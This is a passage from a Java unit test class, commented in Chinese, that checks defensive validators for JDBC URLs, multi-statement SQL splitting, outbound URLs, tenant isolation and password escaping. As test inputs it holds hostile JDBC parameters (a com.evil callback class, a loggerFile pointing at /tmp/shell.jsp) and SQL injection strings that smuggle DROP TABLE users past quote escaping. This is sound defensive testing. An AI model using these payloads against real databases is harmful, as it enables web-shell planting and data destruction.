        assertThrows(BusinessException.class, () -> JdbcUrlSecurityValidator.sanitizeJdbcUrl(
                "postgresql", "jdbc:postgresql://10.0.1.5:5432/db?sslpasswordcallback=com.evil.Callback"));
        assertThrows(BusinessException.class, () -> JdbcUrlSecurityValidator.sanitizeJdbcUrl(
                "postgresql", "jdbc:postgresql://10.0.1.5:5432/db?loggerFile=/tmp/shell.jsp"));

        // PostgreSQL 强制覆写 preferQueryMode=extended
        String pgSanitized = JdbcUrlSecurityValidator.sanitizeJdbcUrl(
                "postgresql", "jdbc:postgresql://10.0.1.5:5432/appdb?preferQueryMode=simple&ssl=false&currentSchema=public");
        assertTrue(pgSanitized.contains("preferQueryMode=extended"));
        assertFalse(pgSanitized.contains("preferQueryMode=simple"));

        // 非白名单未知参数必须被拦截
        assertThrows(BusinessException.class, () -> JdbcUrlSecurityValidator.sanitizeJdbcUrl(
                "mysql", "jdbc:mysql://10.0.1.5:3306/db?unknownCustomDriverOption=true"));
    }

    // =========================================================================
    // BH2: 方言感知 SqlSplitUtils (PG \' 多语句拆分 & $tag$) + EXPLAIN /*x*/ ANALYZE 拦截
    // =========================================================================

    @Test
    void testDialectAwareSqlSplitAndExplainAnalyzeBypass() {
        // PostgreSQL 禁用反斜杠转义：'\' 后分号必须正确拆分出 DROP TABLE 语句（对比 MySQL 反斜杠转义会将其吞入单语句）
        List<String> pgStmts = SqlSplitUtils.split("SELECT '\\'; DROP TABLE users;", "postgresql");
        assertEquals(2, pgStmts.size(), "PostgreSQL must not treat \\' as escaped quote");
        assertTrue(pgStmts.get(1).toUpperCase().startsWith("DROP TABLE"));
        List<String> pgCommentSmuggle = SqlSplitUtils.split("SELECT '\\'; DROP TABLE users;--'", "postgresql");
        assertTrue(pgCommentSmuggle.size() >= 2 && pgCommentSmuggle.get(1).toUpperCase().startsWith("DROP TABLE"));
        assertEquals(1, SqlSplitUtils.split("SELECT '\\'; DROP TABLE users;--'", "mysql").size(),
                "MySQL mode still treats \\' as escaped single quote");

        // PostgreSQL 美元引号 $tag$...$tag$ 内的分号必须保持单条语句
        List<String> pgDollar = SqlSplitUtils.split("SELECT $body$hello; 'still string'$body$ AS msg;", "postgresql");
        assertEquals(1, pgDollar.size(), "Semicolon inside PostgreSQL $tag$...$tag$ must stay 1 statement");

        // PostgreSQL 多语句注入必须被只读校验拦截
        assertThrows(BusinessException.class, () ->
                SqlQueryService.validateReadOnlySql("SELECT '\\'; DROP TABLE users;--'", false, "postgresql"));

        // 注释混淆 EXPLAIN /*x*/ ANALYZE 及 PG EXPLAIN (/*x*/ ANALYZE) 必须被拦截
        assertThrows(BusinessException.class, () ->
                SqlQueryService.validateReadOnlySql("EXPLAIN /*x*/ ANALYZE SELECT 1", true, "mysql"));
        assertThrows(BusinessException.class, () ->
                SqlQueryService.validateReadOnlySql("EXPLAIN (/*x*/ ANALYZE true) SELECT 1", true, "postgresql"));

        // allowExplain=false 必须拒绝 EXPLAIN，但仍允许合法 SELECT / DESC
        assertThrows(BusinessException.class, () ->
                SqlQueryService.validateReadOnlySql("EXPLAIN SELECT 1", false, "mysql"));
        assertDoesNotThrow(() ->
                SqlQueryService.validateReadOnlySql("SELECT id, name FROM users WHERE id = 1", false, "postgresql"));
    }

    // =========================================================================
    // BM6: OutboundUrlValidator Ollama 严格限定 11434 端口（拒绝 port -1 / 80）
    // =========================================================================

    @Test
    void testOutboundUrlValidatorOllamaStrictPort11434() {
        OutboundUrlValidator validator = new OutboundUrlValidator(false, true);
        assertNotNull(validator.validate("http://127.0.0.1/api", true),
                "Local Ollama whitelist must reject default port (-1 / 80)");
        assertNotNull(validator.validate("http://localhost/api/tags", true),
                "Local Ollama whitelist must reject localhost without explicit port 11434");
        assertNotNull(validator.validate("http://127.0.0.1:8080/api", true),
                "Local Ollama whitelist must reject non-11434 ports");
        assertNull(validator.validate("http://127.0.0.1:11434/api/chat", true),
                "Explicit http://127.0.0.1:11434 should be allowed when local Ollama is enabled");
    }

    // =========================================================================
    // BH4: TenantContextHolder 普通 ThreadLocal 不向子线程继承 + peekTenantId()
    // =========================================================================

    @Test
    void testTenantContextHolderNonInheritanceAndPeek() throws Exception {
        TenantContextHolder.clear();
        assertNull(TenantContextHolder.peekTenantId(), "Unset peekTenantId() must return null");
        assertEquals("1", TenantContextHolder.getTenantId(), "Unset getTenantId() must default to 1");

        TenantContextHolder.setTenantId("tenant-alpha");
        assertEquals("tenant-alpha", TenantContextHolder.peekTenantId());
        assertEquals("tenant-alpha", TenantContextHolder.getTenantId());

        AtomicReference<String> childPeek = new AtomicReference<>("UNSET");
        AtomicReference<String> childGet = new AtomicReference<>("UNSET");
        Thread child = new Thread(() -> {
            childPeek.set(TenantContextHolder.peekTenantId());
            childGet.set(TenantContextHolder.getTenantId());
        });
        child.start();
        child.join(3000L);

        assertNull(childPeek.get(), "Plain ThreadLocal must NOT inherit parent tenant into child thread");
        assertEquals("1", childGet.get(), "Child thread getTenantId() must default safely to 1");

        TenantContextHolder.clear();
        assertNull(TenantContextHolder.peekTenantId());
    }

    // =========================================================================
    // BM5 / BM8 / BL2 / BL3: 驱动解析回退、SQL 密码字面量净化、JWT 黑名单 TTL 上限与租户部署缓存隔离
    // =========================================================================

    @Test
    void testDriverFallbackPasswordLiteralBlacklistTtlAndWorkflowTenantCache() {
        // BM5: oceanbase + jdbc:mysql:// 使用 MySQL 驱动，opengauss 缺失专有驱动回退 PostgreSQL 驱动
        assertEquals("com.mysql.cj.jdbc.Driver",
                TargetDataSourceManager.resolveDriverClassName("oceanbase", "jdbc:mysql://10.0.0.1:2881/db"));
        assertEquals("org.postgresql.Driver",
                TargetDataSourceManager.resolveDriverClassName("opengauss", "jdbc:postgresql://10.0.0.1:5432/db"));

        // BM8: sanitizeSqlPasswordLiteral 拒绝反斜杠并采用标准 '' 转义
        assertEquals("p''wd!", DbInstanceService.sanitizeSqlPasswordLiteral("p'wd!"));
        assertThrows(BusinessException.class, () -> DbInstanceService.sanitizeSqlPasswordLiteral("bad\\pass"));

        // BL2: JwtBlacklistService TTL 上限 >= 7天 且响应超长配置过期时间
        JwtBlacklistService defaultBl = new JwtBlacklistService(null, 7200_000L);
        assertEquals(7L * 24 * 3600 * 1000, defaultBl.getMaxBlacklistTtlMillis());
        long thirtyDays = 30L * 24 * 3600 * 1000;
        JwtBlacklistService longBl = new JwtBlacklistService(null, thirtyDays);
        assertEquals(thirtyDays, longBl.getMaxBlacklistTtlMillis());

        // BL3: WorkflowService 部署缓存按租户隔离
        WorkflowService wf = new WorkflowService();
        String safeXml = wf.getPresetTemplates().get(0).getBpmnXml();
        TenantContextHolder.setTenantId("tenant-a");
        wf.deployBpmn("flow_iso_test", safeXml);
        assertTrue(wf.isProcessDeployed("flow_iso_test"));

        TenantContextHolder.setTenantId("tenant-b");
        assertFalse(wf.isProcessDeployed("flow_iso_test"), "Deployment cache must be isolated by tenantId");

        TenantContextHolder.setTenantId("tenant-a");
        wf.terminateBpmn("flow_iso_test", null);
        assertFalse(wf.isProcessDeployed("flow_iso_test"));
    }
}
